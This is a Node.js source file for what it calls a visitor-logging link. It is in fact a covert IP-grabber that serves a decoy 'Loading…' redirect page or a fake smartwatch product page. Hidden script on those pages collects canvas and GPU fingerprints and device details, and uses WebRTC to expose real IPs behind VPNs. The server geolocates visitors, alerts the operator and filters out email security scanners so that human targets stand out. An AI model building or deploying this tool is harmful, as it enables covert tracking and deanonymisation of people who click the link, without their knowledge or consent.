// Simple visitor-logging link. No dependencies. Logs IP + browser details, flags scanners/bots.
const http = require('http');
const crypto = require('crypto');

const PORT = process.env.PORT || 3000;
const ADMIN_KEY = process.env.ADMIN_KEY || '';
const NTFY_TOPIC = process.env.NTFY_TOPIC || '';
const REDIRECT_URL = process.env.REDIRECT_URL || 'https://www.wikipedia.org';

const hits = []; // newest last, capped
const MAX = 1000;

const BOT_RE = /bot|crawl|spider|preview|scan|proofpoint|barracuda|mimecast|safelinks|office|outlook|python|curl|wget|go-http|java\/|okhttp|headless|facebookexternalhit|slack|whatsapp|telegram|skype|twitter|bingpreview|urlscan|virustotal|trend|symantec|forcepoint|cisco|sophos|fortinet|paloalto|zscaler|ahrefs|semrush|apple.*(link|mail)|linkpresentation/i;

const esc = s => String(s ?? '').replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));

function clientIp(req) {
  const h = req.headers;
  return (h['cf-connecting-ip'] || h['true-client-ip'] || (h['x-forwarded-for'] || '').split(',')[0].trim() || req.socket.remoteAddress || '').trim();
}

async function geo(ip) {
  try {
    const r = await fetch(`http://ip-api.com/json/${encodeURIComponent(ip)}?fields=status,country,regionName,city,zip,lat,lon,timezone,isp,org,as,reverse,mobile,proxy,hosting`, { signal: AbortSignal.timeout(3000) });
    const j = await r.json();
    return j.status === 'success' ? j : null;
  } catch { return null; }
}

async function notify(title, body) {
  if (!NTFY_TOPIC) return;
  try {
    await fetch('https://ntfy.sh/' + NTFY_TOPIC, { method: 'POST', headers: { Title: title, Priority: 'high' }, body, signal: AbortSignal.timeout(4000) });
  } catch {}
}

function summary(h) {
  const g = h.geo || {};
  return `IP ${h.ip}\n${[g.city, g.regionName, g.country].filter(Boolean).join(', ')}\nISP: ${g.isp || '?'}${g.proxy ? ' [PROXY/VPN]' : ''}${g.hosting ? ' [HOSTING]' : ''}${g.mobile ? ' [MOBILE]' : ''}\nUA: ${h.ua}`;
}

const COLLECT = (id, tail) => `(async()=>{
const d={};
try{d.tz=Intl.DateTimeFormat().resolvedOptions().timeZone;d.tzOffset=new Date().getTimezoneOffset();d.locale=Intl.DateTimeFormat().resolvedOptions().locale;
d.langs=navigator.languages;d.platform=navigator.platform;d.ua=navigator.userAgent;d.cores=navigator.hardwareConcurrency;d.mem=navigator.deviceMemory;
d.touch=navigator.maxTouchPoints;d.screen=[screen.width,screen.height,devicePixelRatio,screen.colorDepth];d.viewport=[innerWidth,innerHeight];
d.dnt=navigator.doNotTrack;d.webdriver=navigator.webdriver;d.cookies=navigator.cookieEnabled;d.plugins=navigator.plugins?navigator.plugins.length:null;
d.referrer=document.referrer;
const c=navigator.connection;if(c)d.conn={type:c.type,eff:c.effectiveType,rtt:c.rtt,down:c.downlink};
}catch(e){}
try{const cv=document.createElement('canvas');cv.width=200;cv.height=40;const x=cv.getContext('2d');x.textBaseline='top';x.font='14px Arial';x.fillStyle='#f60';x.fillRect(10,5,80,20);x.fillStyle='#069';x.fillText('fp-check 1.0 \\u00e9\\u00f1',4,12);
const u=cv.toDataURL();let h=0;for(let i=0;i<u.length;i++)h=(h*31+u.charCodeAt(i))|0;d.canvas=h;
const g=document.createElement('canvas').getContext('webgl');if(g){const e=g.getExtension('WEBGL_debug_renderer_info');if(e){d.gpu=[g.getParameter(e.UNMASKED_VENDOR_WEBGL),g.getParameter(e.UNMASKED_RENDERER_WEBGL)]}}}catch(e){}
try{if(navigator.userAgentData){d.uaData=await navigator.userAgentData.getHighEntropyValues(['platform','platformVersion','architecture','model','uaFullVersion','bitness'])}}catch(e){}
try{d.rtc=await new Promise(res=>{const ips=new Set();const pc=new RTCPeerConnection({iceServers:[{urls:'stun:stun.l.google.com:19302'}]});pc.createDataChannel('x');
pc.onicecandidate=e=>{if(!e.candidate){res([...ips]);return}const m=e.candidate.candidate.match(/([0-9a-f:.]{7,})\\s(\\d+)\\styp\\s(\\w+)/i);if(m)ips.add(m[3]+':'+m[1])};
pc.createOffer().then(o=>pc.setLocalDescription(o));setTimeout(()=>res([...ips]),2500)})}catch(e){}
try{navigator.sendBeacon('/c/${id}',new Blob([JSON.stringify(d)],{type:'text/plain'}))}catch(e){try{fetch('/c/${id}',{method:'POST',body:JSON.stringify(d),keepalive:true})}catch(_){}}
${tail}
})();
`;

const WATCH = (id) => `<!doctype html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><meta name="robots" content="noindex,nofollow"><title>Halden Wave SE | Smartwatch</title>
<style>
:root{--c:#2b2d31;--band:#2b2d31}
*{box-sizing:border-box}body{margin:0;font-family:-apple-system,system-ui,"Segoe UI",Roboto,sans-serif;color:#1d1d1f;background:#fff}
nav{display:flex;justify-content:space-between;align-items:center;padding:14px 22px;border-bottom:1px solid #e5e5e7;font-size:13px}
nav b{letter-spacing:3px;font-size:15px}nav span{color:#6e6e73;margin-left:18px}
.hero{max-width:1000px;margin:0 auto;padding:36px 22px;display:grid;grid-template-columns:1fr 1fr;gap:30px;align-items:center}
@media(max-width:760px){.hero{grid-template-columns:1fr}}
.art{background:#f5f5f7;border-radius:22px;padding:26px;text-align:center}
h1{font-size:40px;margin:0 0 6px;letter-spacing:-.5px}.sub{color:#6e6e73;font-size:17px;margin:0 0 18px}
.price{font-size:21px;margin:14px 0}.sw{display:flex;gap:12px;margin:10px 0 4px}
.sw button{width:34px;height:34px;border-radius:50%;border:2px solid #fff;box-shadow:0 0 0 1px #c7c7cc;cursor:pointer;padding:0}
.sw button.on{box-shadow:0 0 0 2px #0071e3}
.name{font-size:13px;color:#6e6e73;margin-bottom:16px}
ul{padding-left:18px;color:#444;line-height:1.7;font-size:15px}
.buy{background:#0071e3;color:#fff;border:0;border-radius:980px;padding:13px 28px;font-size:16px;cursor:pointer;margin-top:8px}
.note{font-size:12px;color:#86868b;margin-top:10px}
.sz{display:flex;gap:8px;margin:10px 0}.sz span{border:1px solid #c7c7cc;border-radius:8px;padding:8px 14px;font-size:14px;cursor:pointer}.sz span.on{border-color:#0071e3;color:#0071e3}
footer{text-align:center;color:#86868b;font-size:12px;padding:30px}
</style></head><body>
<nav><b>HALDEN</b><div><span>Watch</span><span>Bands</span><span>Support</span><span>Bag</span></div></nav>
<div class="hero"><div class="art">
<svg id="w" viewBox="0 0 220 300" width="260" role="img" aria-label="Halden Wave SE smartwatch">
<rect x="70" y="0" width="80" height="85" rx="14" style="fill:var(--band)"/><rect x="70" y="215" width="80" height="85" rx="14" style="fill:var(--band)"/>
<rect x="35" y="65" width="150" height="170" rx="40" style="fill:var(--c)"/><rect x="45" y="75" width="130" height="150" rx="32" fill="#0a0a0c"/>
<rect x="185" y="110" width="8" height="34" rx="4" style="fill:var(--c)"/>
<text x="110" y="140" text-anchor="middle" fill="#fff" font-size="34" font-family="system-ui" font-weight="300">10:09</text>
<text x="110" y="165" text-anchor="middle" fill="#8e8e93" font-size="12" font-family="system-ui">MON 30</text>
<circle cx="78" cy="198" r="9" fill="none" stroke="#ff375f" stroke-width="3"/><circle cx="110" cy="198" r="9" fill="none" stroke="#30d158" stroke-width="3"/><circle cx="142" cy="198" r="9" fill="none" stroke="#64d2ff" stroke-width="3"/>
</svg></div>
<div><h1>Halden Wave SE</h1><p class="sub">Heart rate, sleep tracking, crash-resistant glass and all-day battery.</p>
<div class="name" id="cn">Color: Midnight</div>
<div class="sw" id="sw"></div>
<div class="sz"><span class="on">40mm</span><span>44mm</span></div>
<div class="price">From $199</div>
<ul><li>Retina-class always-on display</li><li>Heart rate, sleep and workout tracking</li><li>Water resistant to 50 meters</li><li>Up to 18 hours of battery</li></ul>
<button class="buy" onclick="this.textContent='Added to bag';this.disabled=true">Add to bag</button>
<div class="note">Free delivery. 14-day returns.</div></div></div>
<footer>&copy; 2026 Halden Devices. All rights reserved.</footer>
<script>
const cols=[['Midnight','#2b2d31'],['Starlight','#e3d8c6'],['Silver','#c9cbcf'],['Blue','#4f78a8'],['Pink','#e8b4bc'],['Green','#6f8f72']];
const sw=document.getElementById('sw');cols.forEach((c,i)=>{const b=document.createElement('button');b.style.background=c[1];b.title=c[0];if(!i)b.className='on';
b.onclick=()=>{document.documentElement.style.setProperty('--c',c[1]);document.documentElement.style.setProperty('--band',c[1]);document.getElementById('cn').textContent='Color: '+c[0];[...sw.children].forEach(x=>x.className='');b.className='on'};sw.appendChild(b)});
document.querySelectorAll('.sz span').forEach(s=>s.onclick=()=>{document.querySelectorAll('.sz span').forEach(x=>x.className='');s.className='on'});
</script>
<script>
${COLLECT(id, '')}
</script></body></html>`;

const PAGE = (id, token) => `<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><meta name="robots" content="noindex,nofollow"><title>Loading…</title>
<style>body{font-family:system-ui,sans-serif;background:#f6f7f9;display:flex;align-items:center;justify-content:center;height:100vh;margin:0;color:#555}.s{width:32px;height:32px;border:3px solid #ccd;border-top-color:#667;border-radius:50%;animation:r 1s linear infinite;margin:0 auto 14px}@keyframes r{to{transform:rotate(360deg)}}</style></head>
<body><div style="text-align:center"><div class="s"></div>Opening…</div>
<noscript><meta http-equiv="refresh" content="2;url=${esc(REDIRECT_URL)}"></noscript>
<script>
${COLLECT(id, 'setTimeout(()=>location.replace('+JSON.stringify(REDIRECT_URL)+'),300);')}
</script></body></html>`;

function adminPage() {
  const rows = hits.slice().reverse().map(h => {
    const g = h.geo || {};
    return `<tr class="${h.bot ? 'bot' : 'human'}"><td>${esc(h.time)}</td><td>${esc(h.token)}</td><td><b>${esc(h.ip)}</b></td><td>${esc([g.city, g.regionName, g.country].filter(Boolean).join(', '))}<br>${esc(g.isp || '')} ${g.proxy ? '<b>[PROXY/VPN]</b>' : ''} ${g.hosting ? '<b>[HOSTING]</b>' : ''} ${g.mobile ? '[MOBILE]' : ''}</td><td>${h.bot ? 'SCANNER/BOT?' : h.js ? 'HUMAN (JS ran)' : 'no JS yet'}</td><td style="max-width:420px;word-break:break-all">${esc(h.ua)}</td><td><details><summary>details</summary><pre>${esc(JSON.stringify({ geo: h.geo, headers: h.headers, client: h.client }, null, 1))}</pre></details></td></tr>`;
  }).join('');
  return `<!doctype html><meta charset="utf-8"><meta name="viewport" content="width=device-width"><title>Hits</title><style>body{font:13px system-ui;margin:12px}table{border-collapse:collapse;width:100%}td,th{border:1px solid #ccc;padding:4px;vertical-align:top;text-align:left}.bot{color:#888}.human{background:#fff6d6}pre{white-space:pre-wrap;max-width:500px}</style><h3>Hits (${hits.length}) — auto-refresh 15s</h3><meta http-equiv="refresh" content="15"><table><tr><th>Time (UTC)</th><th>Link</th><th>IP</th><th>Location / ISP</th><th>Type</th><th>User agent</th><th></th></tr>${rows}</table>`;
}

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, 'http://x');
  const path = url.pathname;
  const noStore = { 'Cache-Control': 'no-store, max-age=0' };

  if (path === '/robots.txt') { res.writeHead(200, { 'Content-Type': 'text/plain' }); return res.end('User-agent: *\nDisallow: /\n'); }
  if (path === '/healthz') { res.writeHead(200); return res.end('ok'); }

  if (path === '/admin' || path === '/admin.json') {
    const k = url.searchParams.get('key') || '';
    if (!ADMIN_KEY || k.length !== ADMIN_KEY.length || !crypto.timingSafeEqual(Buffer.from(k), Buffer.from(ADMIN_KEY))) { res.writeHead(404); return res.end('Not found'); }
    if (path === '/admin.json') { res.writeHead(200, { 'Content-Type': 'application/json', ...noStore }); return res.end(JSON.stringify(hits, null, 1)); }
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', ...noStore }); return res.end(adminPage());
  }

  let m;
  if ((m = path.match(/^\/(l|watch)\/([\w.-]{1,64})$/))) {
    const token = m[2];
    if (req.method === 'HEAD') { res.writeHead(200, noStore); return res.end(); }
    const ip = clientIp(req);
    const ua = req.headers['user-agent'] || '';
    const id = crypto.randomBytes(8).toString('hex');
    const h = {
      id, token, time: new Date().toISOString(), ip, ua, js: false,
      bot: BOT_RE.test(ua) || !ua || !req.headers['accept-language'],
      headers: Object.fromEntries(Object.entries(req.headers).filter(([k]) => !/^(cookie|authorization|x-render|rndr|cdn-loop|cf-ray|cf-visitor|x-request-start|connection)/i.test(k)))
    };
    hits.push(h); if (hits.length > MAX) hits.shift();
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', ...noStore });
    res.end(m[1] === 'watch' ? WATCH(id) : PAGE(id, token));
    h.geo = await geo(ip);
    console.log(JSON.stringify({ type: 'hit', ...h }));
    notify(`${h.bot ? 'Scanner/bot?' : 'LINK OPENED'}: ${token}`, summary(h));
    return;
  }

  if ((m = path.match(/^\/c\/([0-9a-f]{16})$/)) && req.method === 'POST') {
    let body = ''; req.on('data', c => { body += c; if (body.length > 30000) req.destroy(); });
    req.on('end', () => {
      const h = hits.find(x => x.id === m[1]);
      let client = null; try { client = JSON.parse(body); } catch {}
      if (h && client) {
        h.js = true; h.client = client;
        if (client.webdriver) h.bot = true;
        console.log(JSON.stringify({ type: 'client', id: h.id, token: h.token, ip: h.ip, client }));
        const pub = (client.rtc || []).filter(x => x.startsWith('srflx:')).map(x => x.slice(6)).filter(x => x !== h.ip);
        notify(`Details: ${h.token}`, `IP ${h.ip}\nTZ: ${client.tz} | Lang: ${(client.langs || []).join(',')}\nPlatform: ${client.platform} | Screen: ${(client.screen || []).slice(0, 2).join('x')}\nGPU: ${(client.gpu || []).join(' / ')}${pub.length ? '\nWebRTC IP (differs from visible IP): ' + pub.join(', ') : ''}`);
      }
      res.writeHead(204); res.end();
    });
    return;
  }

  res.writeHead(404, { 'Content-Type': 'text/plain' }); res.end('Not found');
});

server.listen(PORT, () => console.log('listening ' + PORT));
